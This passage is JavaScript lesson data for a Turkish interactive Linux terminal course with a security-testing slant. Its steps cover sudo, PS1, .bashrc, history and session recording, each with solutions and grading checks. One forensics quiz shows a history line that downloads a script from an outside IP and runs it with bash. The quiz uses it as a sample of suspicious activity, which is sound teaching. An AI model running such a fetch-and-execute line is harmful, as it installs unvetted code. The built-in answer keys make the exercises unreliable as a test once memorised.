              if (/^sudo\b/i.test(l) && !/^sudo\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutun adı küçük harfle sudo.';
              if (/^sudo +i$/.test(l)) return 'Başında - olmayınca sudo, i adında bir komut aradı. Seçenekler - ile başlar.';
              if (/^(sudo +)?root$/.test(l)) return 'root bir komut değil, kullanıcı adı. Onun shell\'ini sudo açar.';
              if (c.arg('cd', '/root')) return '/root, root kullanıcısının home dizini. Oraya girmek seni root yapmaz, önce kullanıcı değişmeli.';
              if (c.used('su')) return 'su, root\'un parolasını ister. Kendi yetkinle geçmek için sudo kullan.';
              if (c.flag('sudo', 'l')) return 'Bu seçenek yalnızca yetkilerini listeler. Root shell açan seçenek başka.';
              if (/^sudo$/.test(l)) return 'sudo tek başına bir şey açmaz. Yanına bir seçenek gerekiyor.';
              return c.used('sudo') && (c.err ? 'sudo bunu çalıştıramadı. Root shell için komut değil, bir seçenek gerekiyor.' : 'sudo ile verdiğin komut root olarak çalıştı ve bitti. Kalıcı bir root shell için bir seçenek gerekiyor.');
            } },
          { id: 'pro-exit', banner: 'images/exit.jpg', setup: ['sudo -i'],
            alt: { question: '"sudo -i" ile açtığın root shell\'de exit yazdın. Ne olur?', output: 'ogrenci@atolye:~$ sudo -i\nroot@atolye:~# exit', options: [
              { t: 'Terminal penceresi kapanır', why: 'Yalnızca en üstteki shell kapanır. Altta kendi shell\'in bekliyordu.' },
              { t: 'Makine yeniden başlar', why: 'exit yalnızca bir shell\'i kapatır, sistemi etkilemez.' },
              { t: 'Kendi kullanıcının shell\'ine dönersin', ok: true, why: 'Shell\'ler üst üste açılır, exit en üsttekini kapatır.' }] },
            teach: '<p>Shell\'ler üst üste açılır. <code>sudo -i</code> yazdığında kendi shell\'in kapanmadı, root shell\'in altında bekliyor. Üsttekini kapatınca ona dönersin.</p><p>root işin bitince hemen çık. Açık unutulan root shell\'de yanlış bir komut bütün sistemi etkiler. Bilgisayarının başına geçen biri de root yetkisini hazır bulur.</p>',
            task: 'Ayarlar bitti. root shell\'i kapat ve kendi kullanıcına dön.',
            hint: 'Komut, İngilizce "çıkış" tabelasında yazan dört harfli kelime.', solution: 'exit',
            why: 'root shell kapandı ve altında bekleyen kendi shell\'ine döndün. Prompt yine $ ile bitiyor. Boş satırda Ctrl+D de aynı işi yapar.',
            check: c => c.shell.user === 'ogrenci' && c.shell.sessions.length === 1 && c.used('exit', 'logout'),
            wrong: c => {
              const l = c.line.trim();
              if (/^(exit|logout)$/i.test(l) && l !== l.toLowerCase()) return 'Linux büyük ve küçük harfi ayırır. Komutu küçük harfle yaz.';
              if (/^(quit|close|q|bye|end|stop|çık|çıkış|kapat)$/i.test(l)) return 'Doğru düşünüyorsun ama bash bu işi başka bir kelimeyle yapar. İpucuna bakabilirsin.';
              if (c.used('exit', 'logout')) return 'En üstteki shell kapandı ama altında bir shell daha varmış. Bir kez daha kapat.';
              if (c.used('su') || c.flag('sudo', 'i') || c.flag('sudo', 's')) return 'Bu, root shell\'in üstüne yeni bir shell açtı. root shell hâlâ altta duruyor. Açmak yerine kapatman gerekiyor.';
              return c.used('cd') && c.shell.user === 'root' && 'Yalnızca dizin değişti, hâlâ root\'sun. Shell\'i kapatman gerekiyor.';
            } },
          { id: 'pro-bare', banner: 'images/bare.jpg',
            alt: { question: 'Prompt "admin@web01" gösteriyor ama bundan emin olmak istiyorsun. Ne yaparsın?', options: [
              { t: 'whoami ve hostname çalıştırırım', ok: true, why: 'PS1 istenen her metni gösterebilir. Bu iki komut ise sisteme sorar.' },
              { t: 'Prompt\'a güvenirim, çünkü onu yalnızca sistem yazar', why: 'Prompt PS1 değişkeninden gelir ve kullanıcı onu değiştirebilir.' },
              { t: 'Terminali kapatıp yeniden açarım', why: 'PS1 dosyadan ayarlanmışsa yeni shell de aynı metni gösterir.' }] },
            teach: '<p>Prompt\'ta ne görüneceğini <code>PS1</code> değişkeni belirler. Uzak bir makinede açılan shell\'de PS1 ayarlı olmayabilir. O zaman yalnızca tek bir işaret görürsün.</p><p>Eksik bilgiyi komutla sorarsın: <code>whoami</code> kullanıcı, <code>hostname</code> makine, <code>pwd</code> dizin.</p>',
            question: 'Uzak bir makinede açılan shell yalnızca "#" gösteriyor. En makul yorum hangisi?',
            options: [
              { t: 'Shell bozulmuş, yazdığın komutları çalıştıramaz', why: 'Prompt yalnızca görünümdür. Sade olması shell\'in çalışmadığını göstermez.' },
              { t: 'Büyük olasılıkla root\'sun, PS1 ayarlı değil', ok: true, why: 'Normal kullanıcıda $, root\'ta # görünür. Yine de whoami ile doğrula, çünkü PS1 her metni gösterecek şekilde değiştirilebilir.' },
              { t: 'Satır bir yorum satırıdır', why: 'Komutta # yorum başlatır. Burada ise # prompt\'un kendisi.' }] },
          { id: 'pro-ps1', banner: 'images/variable.jpg',
            alt: { task: 'HOME değişkeninin değerini ekrana yazdır.', hint: 'PS1 için yaptığının aynısı, başka bir değişken adıyla.', solution: 'echo $HOME',
            why: '/home/ogrenci. cd komutunu tek başına yazınca gittiğin yer de burası.',
            check: c => c.used('echo', 'printenv', 'env') && c.shows('/home/ogrenci'),
            wrong: c => /echo\s+HOME/.test(c.line) && 'Başına $ koymadığın için echo düz "HOME" yazısını bastı.' },
            teach: '<p><b>Değişken</b>, shell\'in bir ad altında sakladığı değerdir. <code>USER</code> kullanıcı adını, <code>PS1</code> prompt\'un biçimini tutar.</p><p><code>echo</code> kendisine verilen metni ekrana yazar. Adın başına <code>$</code> koyarsan shell adın yerine değeri geçirir: <code>echo USER</code> yalnızca USER yazar, <code>echo $USER</code> ise ogrenci yazar.</p><p>Prompt\'un sonundaki $ ile bunun ilgisi yok, yalnızca aynı işaret.</p>',
            task: 'PS1 değişkeninin değerini ekrana yazdır.',
            hint: 'echo kullan ve değişken adının başına $ koy.', solution: 'echo $PS1',
            why: 'Bu bir kalıp: bash prompt\'u yazarken \\u yerine kullanıcıyı, \\h yerine hostname\'i, \\w yerine bulunduğun dizini koyar. \\$ ise normal kullanıcıda $, root\'ta # olur.',
            check: c => c.out.includes('\\u') && !c.line.includes('\\u') && c.used('echo'),
            wrong: c => {
              const l = c.line.trim();
              if (/^echo[$"'{]/.test(l)) return 'echo ile $ arasına boşluk koy.';
              if (/^echo\b/i.test(l) && !/^echo\b/.test(l)) return 'Linux büyük ve küçük harfi ayırır. Komutun adı küçük harfle echo.';
              if (/^\$\{?\w+\}?$/.test(l)) return 'Shell adın yerine değeri koydu, sonra o değeri komut sanıp çalıştırmaya kalktı. Ekrana yazdırmak için başına echo koy.';
              if (/^PS1$/.test(l)) return 'PS1 bir komut değil, değişken adı. Değerini echo ile yazdır.';
              if (/echo\s+\$\s+PS1/.test(l)) return '$ ile PS1 bitişik olmalı.';
              if (/echo\s+('\$|\\\$)/.test(l)) return 'Tek tırnak ve \\ işareti $ karakterinin özelliğini kaldırır. Onlar olmadan dene.';
              if (/echo\s+"?PS1/.test(l)) return 'Başına $ koymadığın için echo düz "PS1" yazısını bastı.';
              if (/echo\s+"?\$\{?ps1/i.test(l)) return 'Değişken adlarında da büyük ve küçük harf ayrıdır. Bu adda bir değişken olmadığı için boş satır geldi.';
              if (c.used('env', 'printenv')) return 'env yalnızca export edilmiş değişkenleri gösterir. PS1 ise bir shell değişkeni, bu yüzden listede yok.';
              if (c.shows('PS1=')) return 'Bu, dosyada yazılı olan ayar. Shell\'in şu an kullandığı değeri echo ile yazdır.';
              return /echo\s+"?\$\w/.test(l) && 'Bu başka bir değişken. Aynısını PS1 için yap.';
            } },
          { id: 'pro-custom', banner: 'images/ps1.jpg',
            alt: { task: 'Prompt\'unu bu kez tarihi gösterecek şekilde değiştir.', hint: 'Kaçış dizisi \\d. Değeri tek tırnak içine al.', solution: "PS1='\\d \\u:\\w\\$ '",
            why: '\\d tarihi yazar. Tek tırnak, \\ işaretinin shell tarafından yutulmasını engeller.',
            check: c => /\\d|\\D\{[^}]*%[Ymd]/.test(c.shell.vars.PS1 || ''),
            wrong: c => ps1Hint(c) || /PS1=/.test(c.line) && 'Prompt değişti ama içinde tarih yok. Tarih için \\d ekle.' },
            teach: '<p>PS1\'i değiştirirsen prompt da değişir. Bash, <b>kaçış dizilerinin</b> yerine bilgiyi koyar:</p><table><tr><td><code>\\u</code></td><td>Kullanıcı</td><td><code>\\h</code></td><td>Hostname</td></tr><tr><td><code>\\w</code></td><td>Çalışma dizini</td><td><code>\\t</code></td><td>Saat, 24 saatlik</td></tr><tr><td><code>\\d</code></td><td>Tarih, gün ve ay adıyla</td><td><code>\\$</code></td><td>$ veya #</td></tr><tr><td><code>\\D{%Y-%m-%d}</code></td><td>Tarih, yıl-ay-gün</td><td><code>\\H</code></td><td>Tam hostname</td></tr></table><p>Örnek: <code>PS1=\'\\u:\\w\\$ \'</code>. Tek tırnağı unutursan shell <code>\\</code> işaretlerini siler. Prompt\'a renk, hedefin IP adresi veya son komutun başarılı olup olmadığı da eklenebilir.</p>',
            task: 'Prompt\'unu saati gösterecek şekilde değiştir. Geri kalanı sana kalmış.',
            hint: 'PS1=\'...\' biçiminde yaz, eşittirin çevresinde boşluk bırakma. Saat için \\t kullan.', solution: "PS1='[\\t] \\u:\\w\\$ '",
            why: 'Prompt\'ta saat olunca hangi komutu ne zaman çalıştırdığını sonradan görebilirsin. Güvenlik testinde not tutarken işe yarar.',
            check: c => /\\[tT@A]|\\D\{/.test(c.shell.vars.PS1 || ''),
            wrong: c => ps1Hint(c) || /PS1=/.test(c.line) && 'Prompt değişti ama içinde saat yok. Saat için \\t ekle.' },
          { id: 'pro-persist', banner: 'images/bashrc.jpg',
            alt: { question: 'Prompt\'unu terminalde değiştirdin, pencereyi kapatıp açtın ve eski prompt geri geldi. Neden?', options: [
              { t: 'PS1 değerini yalnızca root değiştirebilir', why: 'Değiştirebilmiştin. Sorun, değerin kaydedilmemiş olması.' },
              { t: 'Değişiklik yalnızca o shell\'de geçerliydi', ok: true, why: 'Yeni shell PS1\'i dosyalardan yeniden kurar. Kalıcı olması için satır ~/.bashrc içinde olmalı.' },
              { t: 'Terminal her kapanışta ~/.bashrc dosyasını siler', why: 'Dosya yerinde durur. Yazdığın satır oraya hiç eklenmemişti.' }] },
            teach: '<p>Prompt\'ta yaptığın değişiklik yalnızca o shell\'de geçerli, kapatınca kaybolur. Yeni bir terminal açtığında bash, <code>~/.bashrc</code> dosyasındaki komutları sırayla çalıştırır ve prompt\'u oradan kurar.</p><p>Kendin gör: <code>PS1=\'deneme&gt; \'</code> yaz, sonra <code>bash</code> ile yeni bir shell aç. Eskisine <code>exit</code> ile dönersin.</p>',
            question: 'Prompt ayarının yeni terminallerde de geçerli olmasını istiyorsun. Ne yaparsın?',
            options: [
              { t: 'PS1 satırını ~/.bashrc dosyasına eklerim', ok: true, why: 'Yeni terminaller ayarı buradan alır. Açık olan shell\'e hemen uygulamak için source ~/.bashrc yaz. İncelediğin bir hesapta da bu dosyaya bak: buraya eklenen komut her açılışta çalışır.' },
              { t: 'PS1 satırını ~/.bash_history dosyasına eklerim', why: 'Bu dosya geçmiş komutların kaydıdır. Bash onu okur ama içindekileri çalıştırmaz.' },
              { t: 'PS1 değerini export PS1=... ile veririm', why: 'export değeri yalnızca bu shell\'in başlattığı programlara aktarır. Terminal kapanınca o da kaybolur.' }] },
          { id: 'pro-history', banner: 'images/history.jpg',
            alt: { machine: 'depo', task: 'Başka bir sunucudasın. Bu hesabın eski komutlarında açıkta kalmış bir parola var mı?', hint: 'Aynı komut burada da çalışır. mysql satırına bak.', solution: 'history',
            why: 'mysql satırında -p\'den hemen sonra parola yazılı. Parolayı komut satırına yazma: geçmişe kaydolur, çalışırken ps çıktısında da görünebilir.',
            check: c => c.shows('mysql -u app'),
            wrong: histHint },
            teach: '<p>Bash yazdığın komutları aklında tutar, shell kapanınca <code>~/.bash_history</code> dosyasına ekler. <code>history</code> hepsini numarayla listeler. <kbd>↑</kbd> önceki komutu geri getirir, <kbd>Ctrl</kbd> + <kbd>R</kbd> geçmişte arama yapar.</p><p>Sızma testinde kendi yaptıklarını buradan raporlarsın. İncelediğin bir hesapta da daha önce neler yapıldığını görürsün.</p>',
            task: 'Bu hesapla daha önce hangi komutlar çalıştırılmış? Bağlanılan başka bir sunucu var mı?',
            hint: 'İngilizce "geçmiş". Dosyayı cat ile okumak da olur.', solution: 'history',
            why: 'ssh svc-web@10.10.20.7 satırı, bu ağda ikinci bir sunucu olduğunu söylüyor. Geçmiş silinebilir ya da kapatılabilir, bu yüzden tek kanıt sayılmaz.',
            check: c => c.shows('svc-web@10.10.20.7') && c.used('history', 'cat', 'grep', 'tail', 'head'),
            wrong: histHint },
          { id: 'pro-record', banner: 'images/film.jpg',
            alt: { question: 'Müşteri soruyor: "Bu dosyayı okuduğunuzda ekranda ne gördünüz?" Elinde yalnızca .bash_history var. Neyi gösterebilirsin?', options: [
              { t: 'Hangi komutu yazdığını', ok: true, why: 'Dosyada yalnızca komutlar durur. Ekrana gelen çıktı için oturumu script ile kaydetmiş olman gerekirdi.' },
              { t: 'Komutun ekrana yazdığı çıktıyı', why: 'Geçmiş, çıktıyı saklamaz. Yalnızca yazdığın satırları tutar.' },
              { t: 'Komutu ve çıktısını birlikte', why: 'Çıktı bu dosyada yok. Komut satırını gösterebilirsin.' }] },
            teach: '<p>Sızma testinde ne yaptığını sonradan kanıtlaman gerekir. Elindekiler:</p><ul><li>prompt\'taki tarih ve saat: komut ne zaman yazıldı,</li><li><code>~/.bash_history</code>: hangi komutlar yazıldı,</li><li><code>script</code>: oturumda ekranda görünen her şey. <code>script test.log</code> kaydı başlatır, <code>exit</code> bitirir.</li></ul>',
            question: 'Yarın bir müşteride teste başlıyorsun. Rapora komutları çıktılarıyla birlikte koyman isteniyor. Ne yaparsın?',
            options: [
              { t: 'Test bitince .bash_history dosyasını kopyalarım', why: 'O dosyada çıktılar yok, yalnızca komutlar var.' },
              { t: 'Teste başlamadan önce script ile kayıt açarım', ok: true, why: 'Kayıt başladıktan sonra ekrana gelen her şey dosyaya yazılır. Dosyada müşteri verisi de olabilir, onu koru.' },
              { t: 'Test bitince script ile eski oturumu kaydederim', why: 'script geriye dönük çalışmaz. Yalnızca başlatıldıktan sonrasını kaydeder.' }] },
          { id: 'pra-ps1', practice: true, question: 'PS1 içindeki parçaları, ekranda yerlerine geçen değerle eşleştir.',
            pairs: [['\\u', 'mert'], ['\\h', 'web01'], ['\\w', '/var/log'], ['\\t', '14:05:33'], ['\\$', '$ veya #']],
            why: 'Hepsi birleşince mert@web01:/var/log 14:05:33$ gibi bir prompt çıkar. Rapora koyduğun ekran görüntüsünde kim, nerede ve ne zaman sorularını cevaplar.' },
          { id: 'pra-stamp', practice: true, task: 'Rapora ekran görüntüsü koyacaksın. Prompt\'unda tarih yıl-ay-gün biçiminde görünsün, hostname de tam yazılsın.',
            hint: 'Tarih için süslü parantez alan kaçış dizisini kullan. Tam hostname, kısa hostname\'in büyük harflisi.', solution: "PS1='\\D{%Y-%m-%d} \\u@\\H:\\w\\$ '",
            why: 'Tarih yıl-ay-gün olunca satırlar karışmadan sıralanır. \\H alan adını da yazar. Bu makinenin alan adı olmadığı için kısa adla aynı görünüyor.',
            check: c => /\\D\{%Y-%m-%d\}|\\D\{%F\}/.test(c.shell.vars.PS1 || '') && /\\H/.test(c.shell.vars.PS1 || ''),
            wrong: c => { const v = c.shell.vars.PS1 || '', l = c.line;
              if (/PS1=/.test(l) && !/\\/.test(v) && /\\/.test(l)) return ps1Hint(c);
              if (!/PS1=/.test(l)) return ps1Hint(c);
              if (/\\d/.test(v)) return '\\d gün ve ay adını yazar, yılı yazmaz. Biçim verebildiğin \\D{...} dizisini kullan.';
              if (/\\D(?!\{)/.test(v)) return '\\D tek başına çalışmaz. Biçimi hemen ardından süslü parantezle ver.';
              if (/\\D\{/.test(v) && !/\\D\{(%Y-%m-%d|%F)\}/.test(v)) return 'Tarih biçimi istenenden farklı. Sıra yıl, ay, gün ve aralarında tire var.';
              if (/\\h/.test(v)) return '\\h yalnızca kısa adı yazar. Tam hostname için büyük harflisi var.';
              return ps1Hint(c) || (/\\H/.test(v) ? 'Hostname tamam, tarih eksik.' : /\\D/.test(v) ? 'Tarih tamam, tam hostname eksik.' : 'Prompt değişti ama tarih ve tam hostname yok.'); } },
          { id: 'pra-bare', practice: true, question: 'Web uygulamasındaki bir açıktan hedefte shell açtın. Rapora hangi yetkiyi yazarsın?', output: '$ whoami\nwww-data\n$ hostname\nweb01',
            options: [
              { t: 'root yetkisi, çünkü sunucuda komut çalışıyor', why: 'Her kullanıcı komut çalıştırabilir. root olsaydın whoami root yazar, prompt # olurdu.' },
              { t: 'www-data kullanıcısı, root yetkisi yok', ok: true, why: 'whoami kullanıcıyı söylüyor, $ da normal kullanıcıya uyuyor. www-data genellikle web sunucusunun hesabıdır.' },
              { t: 'Belirlenemez, çünkü PS1 ayarlı değil', why: 'Prompt eksik olsa da komutlar çalışıyor. whoami sorunun cevabını verdi.' }] },
          { id: 'pra-danger', practice: true, terminal: true, question: 'Üç terminalin açık. Yanlış yazılan bir silme komutu en büyük zararı hangisinde verir?',
            options: [
              { t: 'ogrenci@test:/tmp$', why: 'Normal kullanıcı, adına göre test makinesi ve geçici dizin. Üçünün en az risklisi bu.' },
              { t: 'root@prod-db:/var/lib#', ok: true, why: '# root olduğunu gösterir: dosya izinleri seni durdurmaz. prod adı üretim makinesini düşündürür, /var/lib ise servislerin verisini tutar.' },
              { t: 'ogrenci@prod-db:~$', why: 'Makine önemli görünüyor ama normal kullanıcısın. Zarar çoğunlukla kendi dosyalarınla sınırlı kalır.' }] },
          { id: 'pra-home', practice: true, setup: ['cd /var/log'], task: '/var/log dizinindesin. Home dizinine en kısa komutla dön.',
            hint: 'cd komutuna yol vermezsen ne olur?', solution: 'cd',
            why: 'En kısası yalnızca cd. cd ~ aynı işi yapar. cd - ise her zaman home dizinine değil, bir önceki dizine döner.',
            check: c => c.used('cd') && c.shell.cwd === c.shell.vars.HOME,
            wrong: homeHint },
          { id: 'pra-relup', practice: true, setup: ['cd /var/www/html'], task: 'Web sitesi hata veriyor ve sitenin dizinindesin. Log\'lara bakmak için göreli yolla /var/log dizinine geç.',
            hint: 'Önce /var dizinine kadar çık: her .. bir basamak. Basamakları / ile ayır, sonuna log ekle.', solution: 'cd ../../log',
            why: 'İlk .. /var/www, ikincisi /var dizinidir, oradan log\'a indin. Aynı yazımı web adreslerindeki path traversal açıklarında da görürsün.',
            check: c => c.shell.cwd === '/var/log' && c.ran.some(x => x.name === 'cd' && /^(\.\/)?\.\./.test(x.args[0] || '')),
            wrong: c => relupHint(c) },
          { id: 'pra-sudocat', practice: true, setup: ['cd'], task: '/root/not.txt dosyasını root shell açmadan, tek komutla oku.',
            hint: 'Önce cat ile dene ve hatayı oku. Sonra aynı komutun başına bir kelime ekle.', solution: 'sudo cat /root/not.txt',
            why: 'Yalnızca cat root olarak çalıştı, prompt $ olarak kaldı. sudo\'yu unuttuğunda sudo !! son komutu root olarak yineler.',
            check: c => c.used('sudo') && c.shell.user !== 'root' && c.shows('altında değil'),
            wrong: sudoHint },
          { id: 'pra-histread', practice: true, question: 'Sunucuda tanımadığın bir program çalışıyor. Hesabın geçmişinde önce hangi satırları araştırırsın?', output: '   40  cd /var/www/html\n   41  ls -l\n   42  wget http://203.0.113.9/k.sh\n   43  bash k.sh\n   44  history',
            options: [
              { t: '40 ve 41: web dizinine geçilip dosyalar listelenmiş', why: 'Sıradan bir bakım işi. Sistemde bir şey değiştirmiyor.' },
              { t: '42 ve 43: internetten bir dosya indirilip çalıştırılmış', ok: true, why: 'wget dosyayı indirir, bash içindeki komutları çalıştırır. Adresi, dosyayı ve o anki oturumu araştırırsın.' },
              { t: '44: geçmişe bakılmış', why: 'history yalnızca listeler. Geçmişin silinmiş olması daha şüpheli olurdu.' }] }
        ]
      },
      {
        id: 'getting-help', title: 'Yardım Almak', kind: 'interactive',
        end: LAB.fig('yardim-son', 1520, 550, { labels: [['apropos', 'Adını bilmediğin komutu bulur', 318], ['--help', 'Seçenekleri kısaca hatırlatır', 612], ['man', 'Bütün ayrıntıyı anlatır', 908], ['explain<wbr>shell', 'Uzun komutu parçalara ayırır', 1201]] }),
        steps: [
          { id: 'hel-ls', banner: 'images/ls.jpg',
            alt: { task: '/var dizinine geçmeden, içinde neler olduğunu listele.', hint: 'ls ve ardından dizinin yolu.', solution: 'ls /var',
            why: 'ls yol verince o dizini listeler, sen yerinde kalırsın. Yol vermezsen bulunduğun dizini listeler.',
            check: c => listed(c, '/var') && c.shell.cwd !== '/var',
            wrong: c => c.shell.cwd === '/var' ? '/var dizinine geçtin. cd ile geri dön, yolu doğrudan ls komutuna ver.' : c.used('ls') && !c.err && !c.arg('ls', '--help') ? 'Bu başka bir dizinin listesi. ls\'in sonuna /var yaz.' : lsHint(c) },
            teach: '<p>Bir aracın bütün seçeneklerini ezberlemen gerekmez, nerede arayacağını bilmen yeter. Bu derste bunun yollarını göreceksin: <code>man</code>, <code>--help</code> ve <code>apropos</code>.</p><p>Denemeleri <code>ls</code> üzerinde yapacaksın. <code>ls</code>, bulunduğun dizindeki dosya ve dizinlerin adlarını listeler. Sonuna yol yazarsan o dizini listeler: <code>ls /etc</code>.</p>',
            task: 'Bulunduğun dizinde neler olduğunu listele.',
            hint: 'İki harfli bir komut, "list" kelimesinden gelir. Yol yazmana gerek yok.', solution: 'ls',
            why: 'Yalnızca adları gördün. Boyut, tarih, izinler ve gizli dosyalar için ls\'e seçenek vermek gerekir. Onları kılavuzdan kendin bulacaksın.',
            check: c => listed(c, c.shell.cwd),
            wrong: c => c.used('ls') && !c.err && !c.arg('ls', '--help') ? 'Bu başka bir dizinin listesi. Bulunduğun dizin için yalnızca ls yaz.' : lsHint(c) },
          { id: 'hel-man', banner: 'images/man.jpg',
            alt: { task: 'Bu kez uname komutunun man sayfasını aç. Sayfada / ile "release" kelimesini arayabilirsin.', hint: 'man ve ardından komutun adı.', solution: 'man uname',
            why: 'Bölüm başlıkları aynı: NAME, SYNOPSIS, DESCRIPTION. Birini okumayı öğrenince diğerlerinde de yolunu bulursun.',
            check: c => c.ran.some(x => x.name === 'man' && x.page && x.args.includes('uname')),
            wrong: c => manHint(c, 'uname') },
            teach: '<p><code>man &lt;komut&gt;</code> kılavuz sayfasını açar. <b>NAME</b> ne işe yaradığını, <b>SYNOPSIS</b> nasıl yazıldığını, <b>DESCRIPTION</b> ayrıntıları ve çoğu zaman seçenekleri anlatır.</p><table><tr><td><kbd>↓</kbd> <kbd>Boşluk</kbd></td><td>Satır satır, sayfa sayfa in</td></tr><tr><td><kbd>/</kbd></td><td>Kelime ara, <kbd>n</kbd> ile sonrakine geç</td></tr><tr><td><kbd>q</kbd></td><td>Çık</td></tr></table>',
            task: 'ls komutunun man sayfasını aç, biraz gez, sonra q ile çık.',
            hint: 'man yaz, ardından kılavuzunu istediğin komutun adını ver.', solution: 'man ls',
            why: 'Gerçek sistemde bu sayfa çok daha uzundur. Baştan sona okumak yerine / ile aradığın kelimeye git.',
            check: c => c.ran.some(x => x.name === 'man' && x.page && x.args.includes('ls')),
            wrong: c => manHint(c, 'ls') },
          { id: 'hel-hidden', banner: 'images/gizli.jpg',
            alt: { question: 'SYNOPSIS satırına göre hangisi zorunlu?', output: 'grep [OPTION]... PATTERN [FILE]...', options: [
              { t: 'OPTION', why: 'Köşeli parantez içinde, yani isteğe bağlı.' },
              { t: 'FILE', why: 'Köşeli parantez içinde. Dosya vermezsen grep girdiyi pipe\'tan okuyabilir.' },
              { t: 'PATTERN', ok: true, why: 'Köşeli parantez içinde olmayan tek parça bu. Üç nokta ise "birden çok olabilir" demek.' }] },
            teach: '<p>SYNOPSIS satırı komutun nasıl yazıldığını gösterir: <code>ls [OPTION]... [FILE]...</code>. Köşeli parantez isteğe bağlı, üç nokta birden çok olabilir demektir. Yani <code>ls</code> tek başına da çalışır.</p><p>Adı nokta ile başlayan dosyalar gizlidir, <code>ls</code> onları kendiliğinden göstermez. Çoğu ayar dosyasıdır. Gizli olmaları onları korumaz, yalnızca listeyi sade tutar.</p>',
            task: 'Home dizinindeki gizli dosyaları da listele. Gereken seçeneği man sayfasından veya --help çıktısından bul.',
            hint: 'Kılavuzda "entries starting with ." geçen satırı ara.', solution: 'ls -a',
            why: '.bashrc ve .bash_history göründü. -a ile gelen . bulunduğun dizin, .. ise üst dizindir. -A bu ikisini atlar.',
            check: c => c.shows('.bashrc') && c.shows('.bash_history') && c.ran.some(x => x.name === 'ls' && x.args.some(allFlag)) && listed(c, c.shell.vars.HOME),
            wrong: hiddenHint },
          { id: 'hel-size', banner: 'images/boyut.jpg',
            alt: { task: 'Home dizinini, en küçük dosya en başta olacak şekilde listele.', hint: 'Boyut sıralamasını bir seçenekle ters çevirebilirsin: "reverse".', solution: 'ls -lSr',
            why: '-S büyükten küçüğe sıralar, -r sırayı ters çevirir. Kısa seçenekler birleştirilebilir.',
            check: c => bySize(c, true),
            wrong: c => sizeHint(c, true) },
            teach: '<p><code>&lt;komut&gt; --help</code> çoğu araçta kısa bir özet yazar ve pager açmaz. Bir seçeneği hatırlamak için man\'den hızlıdır. Çıktı uzunsa pipe ile süzebilirsin:</p><pre>ls --help | grep recursive</pre><p>Solda bir seçeneğin kısa ve uzun adı yan yana durur, <code>-a</code> ve <code>--all</code> gibi. İkisi aynı işi yapar. Hiçbir sıralama seçeneği vermezsen <code>ls</code> ada göre sıralar.</p>',
            task: 'Home dizinini, en büyük dosya en başta olacak şekilde listele.',
            hint: 'Yardım çıktısında "size" kelimesini ara. Büyük ve küçük harfli seçenekler farklıdır.', solution: 'ls -lS',
            why: 'yedek.tar en başta. -l eklersen boyutu da görürsün, -h ile okunur olur: ls -lhS. Dizinlerde yazan 4096, içindekilerin toplamı değildir.',
            check: c => bySize(c, false),
            wrong: c => sizeHint(c, false) },
          { id: 'hel-error', banner: 'images/hata.jpg',
            alt: { question: 'Bu mesaja göre sorun ne?', output: '$ cd /root\nbash: cd: /root: Permission denied', options: [
              { t: '/root diye bir dizin yok', why: 'O zaman son parçada "No such file or directory" yazardı.' },
              { t: '/root dizinine girme yetkin yok', ok: true, why: 'Sorun son parçada: Permission denied. Başta iki ad var, çünkü cd ayrı bir program değil, bash\'in içinde yerleşik bir komut.' },
              { t: 'bash, cd komutunu bulamadı', why: 'O zaman mesaj "bash: cd: command not found" olurdu.' }] },
            teach: '<p>Hata mesajları çoğu zaman iki nokta ile ayrılmış parçalardan oluşur. Soldan sağa oku:</p><pre>$ merhaba\nbash: merhaba: command not found\n│     │        └ sorun: böyle bir komut yok\n│     └ neyle ilgili: merhaba\n└ kim söylüyor: bash</pre><p>Başta <code>bash</code> yerine bir komutun adı varsa o komut çalışmış ama işini yapamamış demektir.</p>',
            question: 'Bu mesaj ne söylüyor?', output: '$ cat ozet.txt\ncat: ozet.txt: No such file or directory',
            options: [
              { t: 'cat kurulu değil, bash onu bulamadı', why: 'O zaman mesaj bash ile başlardı: "bash: cat: command not found".' },
              { t: 'cat çalıştı ama ozet.txt yok', ok: true, why: 'Mesaj cat ile başlıyor, yani komut çalıştı. Önce dosya adını, sonra pwd ile bulunduğun dizini kontrol et. Bazı araçlar ortaya ne yapmaya çalıştığını da ekler: "ls: cannot open directory \'/root\': Permission denied".' },
              { t: 'ozet.txt var ama okuma yetkin yok', why: 'O zaman son parçada "Permission denied" yazardı.' }] },
          { id: 'hel-unameh', banner: 'images/yardim.jpg',
            alt: { task: 'id komutunun kısa yardımını göster.', hint: 'Çoğu araçta çalışan uzun seçeneği kullan.', solution: 'id --help',
            why: '--help, -h\'den daha güvenilir bir tahmindir çünkü -h\'nin anlamı araçtan araca değişir.',
            check: c => c.arg('id', '--help'),
            wrong: c => helpHint(c, 'id') },
            teach: '<p>Bazı araçlarda yardımın kısa bir yazımı da vardır: <code>&lt;komut&gt; -h</code>. Örneğin <code>curl -h</code> ile <code>curl --help</code> aynı çıktıyı verir.</p><p>Ama bu bir kural değildir. Her araç <code>-h</code> seçeneğine kendi anlamını verir, bazısı hiç tanımaz.</p>',
            task: 'uname komutunun kısa yardımını göster. Önce -h deneyip ne olduğuna bakabilirsin.',
            hint: 'Hata mesajının ikinci satırı ne yapman gerektiğini söylüyor.', solution: 'uname --help',
            why: 'uname -h\'yi tanımaz ama hata mesajında doğru yolu gösterir. Hata mesajlarını sonuna kadar okumak çoğu zaman aramaktan hızlıdır.',
            check: c => c.arg('uname', '--help'),
            wrong: c => helpHint(c, 'uname') },
          { id: 'hel-hflag', banner: 'images/sutunlar.jpg',
            alt: { question: 'Tanımadığın bir araçta -h yazarsan ne olur?', options: [
              { t: 'Araca göre değişir', ok: true, why: 'curl\'de yardım açar, ls\'te boyut biçimini değiştirir, uname\'de hata verir. --help daha güvenli bir başlangıçtır.' },
              { t: 'Her zaman yardım metni açılır', why: 'Yaygın bir alışkanlıktır ama kural değildir. ls -h yardım göstermez.' },
              { t: 'Her zaman hata verir', why: 'Birçok araç -h\'yi tanır, yalnızca anlamı farklıdır.' }] },
            teach: '<p><code>ls -l</code> her dosyaya bir satır ayırır. Sütunlar soldan sağa: tür ve izinler, bağlantı sayısı, sahip, grup, boyut, tarih, ad. İlk satırdaki <code>total</code>, listelenenlerin diskte kapladığı yerdir.</p><p>Şimdi <code>ls</code> kılavuzunda <code>-h</code> seçeneğine bak ya da <code>ls -l</code> ile <code>ls -lh</code> çıktılarını karşılaştır.</p>',
            question: 'ls -lh komutundaki -h ne yapar?',
            options: [
              { t: 'Komutun kısa yardım metnini gösterir', why: 'curl\'de öyle, ls\'te değil. ls\'in yardımı --help ile açılır.' },
              { t: 'Gizli (hidden) dosyaları gösterir', why: 'Gizli dosyalar için -a kullanılır.' },
